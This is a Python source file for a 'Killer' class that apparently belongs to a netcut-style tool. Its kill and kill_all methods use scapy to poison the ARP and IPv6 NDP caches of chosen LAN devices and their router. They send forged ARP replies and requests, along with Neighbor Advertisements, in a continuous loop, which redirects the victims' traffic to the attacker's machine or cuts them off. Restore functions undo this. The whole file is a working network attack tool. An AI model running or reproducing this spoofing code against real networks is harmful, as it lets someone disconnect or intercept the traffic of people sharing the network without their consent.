from time import sleep
from scapy.all import ARP, Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp

from models.device import Device
from tools.utils import _is_valid_ipv4, threaded, get_default_iface
from constants import *


def _pick_link_local_or_first(addrs):
    for a in addrs or []:
        if a.lower().startswith('fe80:'):
            return a
    return addrs[0] if addrs else None


class Killer:
    def __init__(self, router=DUMMY_ROUTER):
        self.iface = get_default_iface()
        self.router = router
        self.killed: dict[str, Device] = {}
        self.storage: dict[str, Device] = {}

    def _build_ndp_packets(self, victim: Device, my_mac: str, restore: bool = False):
        """Build IPv6 Neighbor Advertisement spoof or restore packets for dual-stack targets."""
        packets = []
        router_v6_addrs = list(getattr(self.router, 'ipv6_addrs', []) or [])
        victim_v6_addrs = list(getattr(victim, 'ipv6_addrs', []) or [])
        if not router_v6_addrs or not victim_v6_addrs:
            return packets

        victim_dst = _pick_link_local_or_first(victim_v6_addrs)
        router_dst = _pick_link_local_or_first(router_v6_addrs)
        if not victim_dst or not router_dst:
            return packets

        # Victim packets: claim each router IPv6 address is at my_mac (or real router.mac on restore)
        ll_for_victim = self.router.mac if restore else my_mac
        for gw_v6 in router_v6_addrs:
            packets.append(
                Ether(dst=victim.mac)
                / IPv6(src=gw_v6, dst=victim_dst)
                / ICMPv6ND_NA(tgt=gw_v6, R=1, S=1, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=ll_for_victim)
            )

        # Router packets: claim each victim IPv6 address is at my_mac (or real victim.mac on restore)
        ll_for_router = victim.mac if restore else my_mac
        for v_v6 in victim_v6_addrs:
            packets.append(
                Ether(dst=self.router.mac)
                / IPv6(src=v_v6, dst=router_dst)
                / ICMPv6ND_NA(tgt=v_v6, R=0, S=1, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=ll_for_router)
            )

        return packets

    @threaded
    def kill(self, victim: Device, wait_after=1):
        """
        Spoofing victim - dual-stack ARP (IPv4) + NDP (IPv6) poisoning
        """
        if victim.mac in self.killed:
            print(victim.mac, 'is already killed.')
            return

        if self.iface.name == 'NULL':
            print(f'[Killer] Refusing to kill {victim.mac} — no valid interface resolved.')
            return

        self.killed[victim.mac] = victim

        # Get your own MAC address
        my_mac = self.iface.mac
        packets = []

        if _is_valid_ipv4(victim.ip) and _is_valid_ipv4(self.router.ip):
            # Cheat Victim: Tell victim that router's IP is at YOUR MAC (unicast reply)
            to_victim = Ether(dst=victim.mac) / ARP(
                op=2,
                psrc=self.router.ip,
                hwsrc=my_mac,
                hwdst=victim.mac,
                pdst=victim.ip
            )
            # Unicast ARP request fallback (never broadcast, to avoid disconnecting other LAN/Wi-Fi devices)
            to_victim_probe = Ether(dst=victim.mac) / ARP(
                op=1,
                psrc=self.router.ip,
                hwsrc=my_mac,
                hwdst=victim.mac,
                pdst=victim.ip
            )
            # Cheat Router: Tell router that victim's IP is at YOUR MAC
            to_router = Ether(dst=self.router.mac) / ARP(
                op=2,
                psrc=victim.ip,
                hwsrc=my_mac,
                hwdst=self.router.mac,
                pdst=self.router.ip
            )
            # Unicast ARP request to router for routers ignoring unsolicited op=2 replies
            to_router_probe = Ether(dst=self.router.mac) / ARP(
                op=1,
                psrc=victim.ip,
                hwsrc=my_mac,
                hwdst='00:00:00:00:00:00',
                pdst=self.router.ip
            )
            print('to_victim but all in string:')
            print(to_victim.summary())
            print('to_router but all in string:')
            print(to_router.summary())
            packets.extend([to_victim, to_victim_probe, to_router, to_router_probe])

        ndp_packets = self._build_ndp_packets(victim, my_mac, restore=False)
        packets.extend(ndp_packets)

        if not packets:
            print(f'[Killer] No IPv4 or IPv6 addresses to spoof for {victim.mac}.')
            self.killed.pop(victim.mac, None)
            return

        print('Interface:', self.iface.name)
        print('killed', victim.mac, f'(v4={_is_valid_ipv4(victim.ip)}, ndp={len(ndp_packets)})')

        while victim.mac in self.killed and self.iface.name != 'NULL':
            try:
                for pkt in packets:
                    sendp(pkt, iface=self.iface.name, verbose=0)
            except PermissionError as e:
                print(f'[Killer] Permission denied sending spoof packets for {victim.mac}: {e}')
                self.killed.pop(victim.mac, None)
                break
            except Exception as e:
                print(f'[Killer] Error sending spoof packets for {victim.mac}: {e}')
                break
            sleep(wait_after)

    @threaded
    def unkill(self, victim: Device):
        """
        Unspoofing victim - Restore ARP (IPv4) + NDP (IPv6) caches to original state
        """
        self.killed.pop(victim.mac, None)

        restore_packets = []
        if _is_valid_ipv4(victim.ip) and _is_valid_ipv4(self.router.ip):
            restore_packets.append(
                Ether(dst=victim.mac) / ARP(
                    op=2,
                    psrc=self.router.ip,
                    hwsrc=self.router.mac,
                    hwdst=victim.mac,
                    pdst=victim.ip
                )
            )
            restore_packets.append(
                Ether(dst=self.router.mac) / ARP(
                    op=2,
                    psrc=victim.ip,
                    hwsrc=victim.mac,
                    hwdst=self.router.mac,
                    pdst=self.router.ip
                )
            )

        restore_packets.extend(self._build_ndp_packets(victim, self.iface.mac, restore=True))

        if self.iface.name != 'NULL' and restore_packets:
            print(f'Restoring ARP/NDP cache for {victim.mac}')
            for _ in range(5):
                try:
                    for pkt in restore_packets:
                        sendp(pkt, iface=self.iface.name, verbose=0)
                except PermissionError as e:
                    print(f'[Killer] Permission denied restoring cache for {victim.mac}: {e}')
                    break
                except Exception as e:
                    print(f'[Killer] Error restoring cache for {victim.mac}: {e}')
                    break
                sleep(0.1)

            print(f'Restored ARP/NDP cache for {victim.mac}')

        print('unkilled', victim.mac)

    def kill_all(self, device_list: list[Device], exclude_macs: set = frozenset()):
        """
        Safely kill all devices
        """
        for device in device_list[:]:
            if device.admin or device.mac in exclude_macs:
                continue
            if device.mac not in self.killed:
                self.kill(device)

    def unkill_all(self, restore=False):
        """
        Safely unkill all devices killed previously.
        When restore=True, sends a single-pass ARP/NDP restoration for each device.
        """
        for mac, victim in list(self.killed.items()):
            self.killed.pop(mac, None)
            if restore and self.iface.name != 'NULL':
                try:
                    if _is_valid_ipv4(victim.ip) and _is_valid_ipv4(self.router.ip):
                        sendp(
                            Ether(dst=victim.mac) / ARP(
                                op=2, psrc=self.router.ip, hwsrc=self.router.mac,
                                hwdst=victim.mac, pdst=victim.ip
                            ),
                            iface=self.iface.name,
                            verbose=0
                        )
                        sendp(
                            Ether(dst=self.router.mac) / ARP(
                                op=2, psrc=victim.ip, hwsrc=victim.mac,
                                hwdst=self.router.mac, pdst=self.router.ip
                            ),
                            iface=self.iface.name,
                            verbose=0
                        )
                    for pkt in self._build_ndp_packets(victim, self.iface.mac, restore=True):
                        sendp(pkt, iface=self.iface.name, verbose=0)
                except Exception as e:
                    print(f'[Killer] Error restoring {mac}: {e}')
            print('unkilled', mac)

    def store(self):
        """
        Save a copy of previously killed devices
        """
        self.storage = dict(self.killed)

    def release(self):
        """
        Remove the stored copy of killed devices
        """
        self.storage = {}

    def rekill_stored(self, new_devices: list[Device], exclude_macs: set = frozenset()):
        """
        Re-kill old devices in self.storage
        """
        for _, old in self.storage.items():
            for new in new_devices:
                if old.mac == new.mac:
                    old.ip = new.ip
                    old.ipv6 = getattr(new, 'ipv6', old.ipv6)
                    old.ipv6_addrs = list(getattr(new, 'ipv6_addrs', old.ipv6_addrs))
                    break

            if all(old.mac != new.mac for new in new_devices):
                print(f'Updating with old device: {old}')
                new_devices.append(old)

            if old.mac in exclude_macs:
                continue

            self.kill(old)
